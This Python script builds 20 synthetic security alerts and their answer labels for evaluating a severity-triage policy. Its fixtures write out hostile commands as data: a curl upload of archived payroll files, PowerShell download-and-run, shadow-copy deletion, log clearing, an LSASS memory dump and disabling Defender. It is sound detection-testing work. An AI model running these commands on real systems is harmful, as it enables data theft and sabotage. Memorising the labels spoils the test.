"""Third held-out evaluation set (20 alerts): policy v3 vs v4 on unseen alerts.

Built on 2026-12-03, after policy v4 (v3 plus a precedence rule and Critic round memory) was
written and frozen. Labels follow the written v4 policy (triage_agents/severity_policy.py) and
were committed before any model ran on these alerts. v4 was designed from one alert (HOLD2-17);
nothing here was used to design it.

What the set tests:
- Conflict cases (6): a strong behavior that past history for the SAME behavior explains.
  Authorized activity -> low (verify), a past false positive -> informational. Two match only
  through host history (HOLD3-14, HOLD3-16), the path the code does not tag.
- Control cases (3): history that must NOT lower severity: a past confirmed incident
  (HOLD3-09), and benign history that covers a DIFFERENT behavior than the one now seen
  (HOLD3-04 by host, HOLD3-10 by file name).
- Regular cases (11) across all five levels, to catch side effects of the new wording.

Six past alerts were added to data/past_alerts_seed.json for this set (PA-2026-1119..1125),
because the existing benign entries had all been used by earlier sets.

Usage:  uv run python eval/heldout3/make_alerts.py
"""

from __future__ import annotations

import json
import random
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))

from make_alerts import SYS32, conn, dns, explorer, fake_hash, proc, ps_enc, timer  # noqa: E402

from triage_agents.schemas import AlertBundle  # noqa: E402

OUT = HERE / "alerts"
PS = SYS32 + r"\WindowsPowerShell\v1.0\powershell.exe"
CMD = SYS32 + r"\cmd.exe"
RUNDLL32 = SYS32 + r"\rundll32.exe"

# Hashes shared with the history seed (data/past_alerts_seed.json).
HOTRELOAD_SHA = fake_hash("hold3-19")


# ---------------------------------------------------------------- critical

def h01():
    u = "CORP\\hmoore"
    archive = r"C:\Users\hmoore\AppData\Local\Temp\q.7z"
    curl = SYS32 + r"\curl.exe"
    return {
        "alert_id": "HOLD3-01", "title": "Archive created, then a large upload from a workstation", "source": "NDR",
        "host": "WS-FIN-61", "description": "An archive was created in Temp and outbound volume rose sharply.",
        "process_events": [
            explorer(u),
            proc(10, 8100, 2000, CMD, "cmd.exe", u),
            proc(20, 8110, 8100, r"C:\Program Files\7-Zip\7z.exe",
                 rf'"C:\Program Files\7-Zip\7z.exe" a -pQ4close {archive} C:\Users\hmoore\Documents\Payroll', u),
            proc(95, 8120, 8100, curl, rf"curl.exe -T {archive} https://transfer.filedrop-share.example/upload", u),
        ],
        "network_connections": [
            conn(97, 8120, "203.0.113.177", 443, 16_800_000, 42_000, "transfer.filedrop-share.example", src="10.20.7.61"),
            conn(140, 8120, "203.0.113.177", 443, 17_300_000, 39_000, "transfer.filedrop-share.example", src="10.20.7.61"),
        ],
        "dns_queries": [dns(96, "transfer.filedrop-share.example", ["203.0.113.177"])],
    }


def h02():
    u = "NT AUTHORITY\\SYSTEM"
    dropper = r"C:\ProgramData\PerfLogs\svcupd.exe"
    return {
        "alert_id": "HOLD3-02", "title": "Volume snapshot commands from an unknown service", "source": "EDR",
        "host": "SRV-APP-11", "description": "A service binary outside Program Files ran snapshot commands.",
        "process_events": [
            proc(0, 900, 700, SYS32 + r"\services.exe", "services.exe", u),
            proc(30, 6400, 900, dropper, dropper + " -svc", u),
            proc(62, 6410, 6400, CMD, "cmd.exe /c vssadmin delete shadows /all /quiet", u),
            proc(63, 6420, 6410, SYS32 + r"\vssadmin.exe", "vssadmin delete shadows /all /quiet", u),
            proc(70, 6430, 6400, SYS32 + r"\vssadmin.exe",
                 "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB", u),
        ],
    }


def h03():
    rng = random.Random(303_303)
    u = "CORP\\gdavis"
    implant = r"C:\Users\gdavis\AppData\Roaming\MeetSync\meetsyncd.exe"
    return {
        "alert_id": "HOLD3-03", "title": "Per-user app with steady outbound traffic started shell commands",
        "source": "EDR", "host": "WS-OPS-58",
        "description": "A process in the user profile connects out on a schedule and later ran commands.",
        "process_events": [
            explorer(u),
            proc(4, 5100, 2000, implant, implant + " --tray", u),
            proc(1020, 5110, 5100, CMD, "cmd.exe /c whoami /groups", u),
            proc(1045, 5120, 5100, CMD, "cmd.exe /c net user /domain", u),
            proc(1080, 5130, 5100, CMD, "cmd.exe /c nltest /domain_trusts", u),
            proc(1110, 5140, 5100, CMD, "cmd.exe /c ipconfig /all", u),
        ],
        "network_connections": [conn(t, 5100, "198.51.100.187", 443, rng.randint(350, 650), rng.randint(800, 1400),
                                     "api.meetsync-cloud.example", src="10.20.5.58")
                                for t in timer(rng, 12, 11, 90, 4)],
        "dns_queries": [dns(10, "api.meetsync-cloud.example", ["198.51.100.187"])],
    }


def h04():
    # Control: WS-IT-01 has authorized history for discovery commands, not for clearing logs.
    u = "CORP\\it-admin3"
    return {
        "alert_id": "HOLD3-04", "title": "Event logs cleared on an IT workstation", "source": "SIEM",
        "host": "WS-IT-01", "description": "Security and System logs were cleared at 02:40 local time.",
        "process_events": [
            explorer(u),
            proc(15, 7200, 2000, CMD, "cmd.exe", u),
            proc(31, 7210, 7200, SYS32 + r"\wevtutil.exe", "wevtutil cl Security", u),
            proc(33, 7220, 7200, SYS32 + r"\wevtutil.exe", "wevtutil cl System", u),
        ],
    }


# ---------------------------------------------------------------- high

def h05():
    u = "CORP\\swhite"
    excel = r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE"
    return {
        "alert_id": "HOLD3-05", "title": "Spreadsheet followed by PowerShell network activity", "source": "EDR",
        "host": "WS-HR-27", "description": "A workbook from email was opened, then PowerShell ran.",
        "process_events": [
            explorer(u),
            proc(6, 4300, 2000, excel, r'EXCEL.EXE "C:\Users\swhite\Downloads\Q4_bonus_review.xlsm"', u),
            proc(40, 4310, 4300, PS,
                 'powershell.exe -NoP -c "IWR http://203.0.113.91/c.png -OutFile $env:TEMP\\c.exe; '
                 'Start-Process $env:TEMP\\c.exe"', u),
        ],
        "network_connections": [conn(42, 4310, "203.0.113.91", 80, 420, 183_000, src="10.20.8.27")],
    }


def h06():
    u = "CORP\\ytan"
    fake = r"C:\Users\ytan\AppData\Roaming\Microsoft\Windows\csrss.exe"
    return {
        "alert_id": "HOLD3-06", "title": "System process name running from a user profile", "source": "EDR",
        "host": "WS-MKT-33", "description": "A process named like a Windows component started at logon.",
        "process_events": [explorer(u), proc(9, 3700, 2000, fake, fake, u)],
    }


def h07():
    return {
        "alert_id": "HOLD3-07", "title": "Unsigned download with process-manipulation imports", "source": "EDR",
        "host": "WS-SUP-14", "description": "Static scan of C:\\Users\\rkhan\\Downloads\\setup_helper.exe.",
        "file": {"file_name": "setup_helper.exe", "sha256": fake_hash("hold3-07"), "size_bytes": 88_064,
                 "file_type": "PE32+ executable (GUI)", "signed": False,
                 "imports": {"KERNEL32.dll": ["CreateProcessW", "VirtualAllocEx", "WriteProcessMemory",
                                              "GetThreadContext", "SetThreadContext", "ResumeThread", "ExitProcess"],
                             "ntdll.dll": ["NtUnmapViewOfSection"]},
                 "sections": [{"name": ".text", "virtual_size": 45_056, "raw_size": 45_056, "entropy": 6.2},
                              {"name": ".rdata", "virtual_size": 16_384, "raw_size": 16_384, "entropy": 4.7},
                              {"name": ".rsrc", "virtual_size": 24_576, "raw_size": 24_576, "entropy": 5.1}],
                 "strings": ["svchost.exe", "setup complete"]},
    }


def h08():
    u = "CORP\\fali"
    return {
        "alert_id": "HOLD3-08", "title": "rundll32 loaded a file from a temp folder", "source": "EDR",
        "host": "WS-LEG-20", "description": "A shortcut on the desktop started cmd.exe, then rundll32.",
        "process_events": [
            explorer(u),
            proc(14, 6000, 2000, CMD, r"cmd.exe /c start rundll32 C:\Users\fali\AppData\Local\Temp\thumbs.dat,DllRegisterServer", u),
            proc(15, 6010, 6000, RUNDLL32, r"rundll32 C:\Users\fali\AppData\Local\Temp\thumbs.dat,DllRegisterServer", u),
        ],
    }


def h09():
    # Control: the file name matches a past CONFIRMED incident; that raises confidence, not severity.
    u = "CORP\\pmartin"
    exe = r"C:\Users\pmartin\AppData\Roaming\OffUpd\offupd.exe"
    return {
        "alert_id": "HOLD3-09", "title": "Logon autostart entry added for a per-user program", "source": "EDR",
        "host": "WS-ACC-40", "description": "A registry autostart value was created from a command shell.",
        "process_events": [
            explorer(u),
            proc(20, 5500, 2000, CMD, "cmd.exe", u),
            proc(26, 5510, 5500, SYS32 + r"\reg.exe",
                 r'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v OfficeUpdate /t REG_SZ /d "'
                 + exe + '" /f', u),
            proc(30, 5520, 2000, exe, exe, u),
        ],
    }


def h10():
    # Control: vendor_updater.exe has a past FALSE POSITIVE for a high-entropy section, not for this.
    updater = r"C:\ProgramData\VendorApp\Update\vendor_updater.exe"
    u = "NT AUTHORITY\\SYSTEM"
    return {
        "alert_id": "HOLD3-10", "title": "Updater process changed endpoint protection settings", "source": "EDR",
        "host": "WS-ENG-38", "description": "A software updater started PowerShell, which changed Defender settings.",
        "process_events": [
            proc(0, 900, 700, SYS32 + r"\services.exe", "services.exe", u),
            proc(12, 4800, 900, updater, f'"{updater}" /apply', u),
            proc(19, 4810, 4800, PS,
                 'powershell.exe -NoP -c "Set-MpPreference -DisableRealtimeMonitoring $true '
                 '-DisableIOAVProtection $true"', u),
        ],
    }


# ---------------------------------------------------------------- medium

def h11():
    rng = random.Random(1_111_311)
    alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"
    names = ["".join(rng.choice(alphabet) for _ in range(rng.randint(14, 18))) + ".example" for _ in range(12)]
    return {
        "alert_id": "HOLD3-11", "title": "Many failed lookups of random-looking names", "source": "DNS sensor",
        "host": "WS-ENG-47", "description": "One host looked up a dozen unfamiliar names in two minutes; none resolved.",
        "dns_queries": [dns(5 + 10 * i, n) for i, n in enumerate(names)],
    }


def h12():
    u = "CORP\\lmendes"
    enc = ps_enc("Get-Process | Select-Object Name,Id | Out-File $env:TEMP\\pl.txt")
    return {
        "alert_id": "HOLD3-12", "title": "Hidden PowerShell with an encoded command", "source": "EDR",
        "host": "WS-SAL-29", "description": "PowerShell started with a hidden window from a command shell.",
        "process_events": [
            explorer(u),
            proc(11, 3300, 2000, CMD, "cmd.exe", u),
            proc(18, 3310, 3300, PS, f"powershell.exe -NoP -W Hidden -Enc {enc}", u),
        ],
    }


# ---------------------------------------------------------------- low

def h13():
    # Conflict: authorized purple-team persistence test; history matches by file name AND host.
    u = "CORP\\pt-operator"
    exe = r"C:\ProgramData\PurpleTeam\pt_persist.exe"
    return {
        "alert_id": "HOLD3-13", "title": "Scheduled task created for a program in ProgramData", "source": "EDR",
        "host": "WS-PT-02", "description": "A logon task was registered from a command shell.",
        "process_events": [
            explorer(u),
            proc(9, 4400, 2000, CMD, "cmd.exe", u),
            proc(16, 4410, 4400, SYS32 + r"\schtasks.exe",
                 f'schtasks /create /tn "PT Persist Check" /tr "{exe}" /sc onlogon /rl highest /f', u),
        ],
    }


def h14():
    # Conflict: authorized penetration test on the lab host; matches through HOST history only.
    u = "CORP\\pentest-02"
    return {
        "alert_id": "HOLD3-14", "title": "Process memory dump through a system DLL", "source": "EDR",
        "host": "PEN-LAB-03", "description": "rundll32 invoked a dump function of comsvcs.dll.",
        "process_events": [
            explorer(u),
            proc(10, 5900, 2000, CMD, "cmd.exe", u),
            proc(24, 5910, 5900, RUNDLL32,
                 r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 688 "
                 r"C:\Users\pentest-02\AppData\Local\Temp\m.dmp full", u),
        ],
    }


def h15():
    # Conflict: authorized red-team DNS-tunneling tool; matches by file name (different host).
    rng = random.Random(1_515_151)
    alphabet = "abcdefghijklmnopqrstuvwxyz234567"
    queries = ["".join(rng.choice(alphabet) for _ in range(48)) + f".q{i}.t.rt-dnslab.example" for i in range(14)]
    u = "CORP\\redteam-op3"
    tool = r"C:\Users\redteam-op3\AppData\Local\Temp\rt_dnsprobe.exe"
    return {
        "alert_id": "HOLD3-15", "title": "Long DNS queries under one parent domain", "source": "DNS sensor",
        "host": "WS-RT-07", "description": "Repeated long subdomain lookups from one process.",
        "process_events": [explorer(u), proc(3, 6700, 2000, tool, tool + " --interval 2", u)],
        "dns_queries": [dns(5 + 2 * i, q, ["198.51.100.150"]) for i, q in enumerate(queries)],
    }


def h16():
    # Conflict: mshta remote HTA on the red-team host, where the same kind of activity was
    # authorized before; new domain, so it matches through HOST history only.
    u = "CORP\\redteam-op1"
    return {
        "alert_id": "HOLD3-16", "title": "mshta fetched a remote HTA", "source": "EDR",
        "host": "WS-RT-01", "description": "mshta.exe was started with a URL.",
        "process_events": [
            explorer(u),
            proc(7, 3600, 2000, SYS32 + r"\mshta.exe", "mshta.exe https://stage.rt-opslab.example/q4/loader.hta", u),
        ],
        "network_connections": [conn(8, 3600, "198.51.100.245", 443, 900, 14_200, "stage.rt-opslab.example",
                                     src="10.20.9.31")],
        "dns_queries": [dns(7, "stage.rt-opslab.example", ["198.51.100.245"])],
    }


def h17():
    return {
        "alert_id": "HOLD3-17", "title": "Unsigned utility saved to a desktop", "source": "EDR",
        "host": "WS-ACC-12", "description": "Static scan of C:\\Users\\ochen\\Desktop\\ledger_export.exe.",
        "file": {"file_name": "ledger_export.exe", "sha256": fake_hash("hold3-17"), "size_bytes": 57_344,
                 "file_type": "PE32+ executable (console)", "signed": False,
                 "imports": {"KERNEL32.dll": ["LoadLibraryW", "GetProcAddress", "IsDebuggerPresent", "CreateFileW",
                                              "WriteFile", "ExitProcess"]},
                 "sections": [{"name": ".text", "virtual_size": 32_768, "raw_size": 32_768, "entropy": 6.1},
                              {"name": ".rdata", "virtual_size": 12_288, "raw_size": 12_288, "entropy": 4.6},
                              {"name": ".data", "virtual_size": 4_096, "raw_size": 4_096, "entropy": 2.0}],
                 "strings": ["https://203.0.113.60/api/v1/sync", r"HKCU\Software\LedgerExport", "export.csv"]},
    }


# ---------------------------------------------------------------- informational

def h18():
    # Conflict: corporate deployment agent; its download was closed as a false positive before.
    agent = r"C:\ProgramData\CorpDeploy\pkgdeploy.exe"
    msi = r"C:\ProgramData\CorpDeploy\cache\7zip-24.08.msi"
    u = "NT AUTHORITY\\SYSTEM"
    return {
        "alert_id": "HOLD3-18", "title": "Service process downloaded and ran an installer", "source": "EDR",
        "host": "WS-OPS-71", "description": "PowerShell fetched a package and msiexec installed it.",
        "process_events": [
            proc(0, 900, 700, SYS32 + r"\services.exe", "services.exe", u),
            proc(10, 5300, 900, agent, f'"{agent}" --run-queue', u),
            proc(14, 5310, 5300, PS,
                 'powershell.exe -NoProfile -Command "Invoke-WebRequest -Uri '
                 f'https://pkgs.corp-deploy.example/packages/7zip-24.08.msi -OutFile {msi}"', u),
            proc(41, 5320, 5300, SYS32 + r"\msiexec.exe", f"msiexec.exe /i {msi} /qn", u),
        ],
        "network_connections": [conn(15, 5310, "203.0.113.140", 443, 1_100, 1_640_000, "pkgs.corp-deploy.example",
                                     src="10.20.4.71")],
        "dns_queries": [dns(14, "pkgs.corp-deploy.example", ["203.0.113.140"])],
    }


def h19():
    # Conflict: same file (hash) was closed as a false positive for these imports before.
    return {
        "alert_id": "HOLD3-19", "title": "Developer tool with process-memory imports", "source": "EDR",
        "host": "WS-DEV-09",
        "description": "Static scan of C:\\Users\\ajones\\AppData\\Local\\DevTools\\hotreload-agent.exe.",
        "file": {"file_name": "hotreload-agent.exe", "sha256": HOTRELOAD_SHA, "size_bytes": 143_360,
                 "file_type": "PE32+ executable (console)", "signed": False,
                 "imports": {"KERNEL32.dll": ["OpenProcess", "VirtualAllocEx", "WriteProcessMemory",
                                              "CreateRemoteThread", "ReadProcessMemory", "CloseHandle"]},
                 "sections": [{"name": ".text", "virtual_size": 94_208, "raw_size": 94_208, "entropy": 6.3},
                              {"name": ".rdata", "virtual_size": 36_864, "raw_size": 36_864, "entropy": 5.0},
                              {"name": ".data", "virtual_size": 8_192, "raw_size": 4_096, "entropy": 2.4}],
                 "strings": ["HotReload agent 3.2", "attach to debug build", "symbols loaded"]},
    }


def h20():
    return {
        "alert_id": "HOLD3-20", "title": "Keyboard-hook imports in a system accessibility tool", "source": "EDR",
        "host": "WS-HR-33", "description": "Static scan of C:\\Windows\\System32\\osk.exe after an integrity alert.",
        "file": {"file_name": "osk.exe", "sha256": fake_hash("hold3-20"), "size_bytes": 690_176,
                 "file_type": "PE32+ executable (GUI)", "signed": True,
                 "imports": {"USER32.dll": ["SetWindowsHookExW", "GetAsyncKeyState", "SendInput",
                                            "CallNextHookEx"],
                             "KERNEL32.dll": ["CreateFileW", "GetModuleHandleW"]},
                 "sections": [{"name": ".text", "virtual_size": 401_408, "raw_size": 401_408, "entropy": 6.2},
                              {"name": ".rdata", "virtual_size": 163_840, "raw_size": 163_840, "entropy": 5.1},
                              {"name": ".rsrc", "virtual_size": 118_784, "raw_size": 118_784, "entropy": 4.4}],
                 "strings": ["On-Screen Keyboard", "Microsoft Corporation"]},
    }


LABELS = {
    "HOLD3-01": {"severity": "critical", "techniques": ["T1560.001", "T1567"],
                 "why": "Payroll folder archived with a password, then ~34 MB uploaded to a file-sharing site."},
    "HOLD3-02": {"severity": "critical", "techniques": ["T1490"],
                 "why": "Unknown service in ProgramData deleted all shadow copies and shrank shadow storage."},
    "HOLD3-03": {"severity": "critical", "techniques": ["T1071.001", "T1033", "T1087.002", "T1482", "T1016"],
                 "why": "Steady beacon from a per-user app, then discovery commands from it: hands-on attacker."},
    "HOLD3-04": {"severity": "critical", "techniques": ["T1685.005"],
                 "why": "Security and System logs cleared at night. The host's authorized history covers "
                        "discovery commands, not log clearing (control: history must not lower this)."},
    "HOLD3-05": {"severity": "high", "techniques": ["T1204.002", "T1059.001", "T1105"],
                 "why": "Macro workbook started PowerShell that downloaded and ran an executable; no impact yet."},
    "HOLD3-06": {"severity": "high", "techniques": ["T1036.005"],
                 "why": "csrss.exe running from the user profile: masquerading as a system binary."},
    "HOLD3-07": {"severity": "high", "techniques": ["T1055.012"],
                 "why": "Unsigned download built for process hollowing (unmap, write, set context, resume)."},
    "HOLD3-08": {"severity": "high", "techniques": ["T1218.011"],
                 "why": "rundll32 running code from a .dat file in Temp."},
    "HOLD3-09": {"severity": "high", "techniques": ["T1547.001"],
                 "why": "Run key for a per-user binary whose name matches a past confirmed infostealer: raises "
                        "confidence, not severity (control)."},
    "HOLD3-10": {"severity": "high", "techniques": ["T1685"],
                 "why": "Updater disabled Defender real-time protection. Its past false positive was for a "
                        "high-entropy section, not this (control: history must not lower this)."},
    "HOLD3-11": {"severity": "medium", "techniques": ["T1568.002"],
                 "why": "Burst of failed lookups of random-looking names: DGA-like, nothing else observed."},
    "HOLD3-12": {"severity": "medium", "techniques": ["T1059.001", "T1027.010", "T1564.003"],
                 "why": "Hidden, encoded PowerShell; it only lists processes to a file. Obfuscation alone."},
    "HOLD3-13": {"severity": "low", "techniques": ["T1053.005"],
                 "why": "Purple-team operator on the purple-team host creating the same persistence test that "
                        "was authorized before; low, confirm the test is scheduled."},
    "HOLD3-14": {"severity": "low", "techniques": ["T1003.001"],
                 "why": "LSASS dump on the pentest lab host, where the same activity was an authorized test; "
                        "low, confirm the engagement is active."},
    "HOLD3-15": {"severity": "low", "techniques": ["T1071.004"],
                 "why": "Red-team operator running the red-team DNS tunneling tool that was authorized before; "
                        "low, confirm the exercise."},
    "HOLD3-16": {"severity": "low", "techniques": ["T1218.005"],
                 "why": "Red-team host and operator running a remote HTA, the same activity authorized on this "
                        "host before; low, confirm the exercise."},
    "HOLD3-17": {"severity": "low", "techniques": [],
                 "why": "Unsigned utility with dynamic API resolution and a URL string; weak signals only."},
    "HOLD3-18": {"severity": "informational", "techniques": [],
                 "why": "Corporate deployment agent installing a package from its own repository; the same "
                        "alert was closed as a false positive."},
    "HOLD3-19": {"severity": "informational", "techniques": [],
                 "why": "Developer hot-reload tool; this exact file was closed as a false positive for its "
                        "injection imports."},
    "HOLD3-20": {"severity": "informational", "techniques": [],
                 "why": "Signed On-Screen Keyboard in System32; keyboard hooks are its job."},
}

# Which alerts test the new precedence rule, and which must not be lowered by history.
SUBSETS = {"conflict": ["HOLD3-13", "HOLD3-14", "HOLD3-15", "HOLD3-16", "HOLD3-18", "HOLD3-19"],
           "control": ["HOLD3-04", "HOLD3-09", "HOLD3-10"]}

BUILDERS = [h01, h02, h03, h04, h05, h06, h07, h08, h09, h10,
            h11, h12, h13, h14, h15, h16, h17, h18, h19, h20]


def main() -> None:
    OUT.mkdir(parents=True, exist_ok=True)
    for build in BUILDERS:
        alert = build()
        AlertBundle.model_validate(alert)
        (OUT / f"{alert['alert_id']}.json").write_text(json.dumps(alert, indent=1) + "\n", encoding="utf-8", newline="\n")
    (HERE / "labels.json").write_text(json.dumps(LABELS, indent=1) + "\n", encoding="utf-8", newline="\n")
    (HERE / "subsets.json").write_text(json.dumps(SUBSETS, indent=1) + "\n", encoding="utf-8", newline="\n")
    print(f"wrote {len(BUILDERS)} alerts, eval/heldout3/labels.json and subsets.json")


if __name__ == "__main__":
    main()
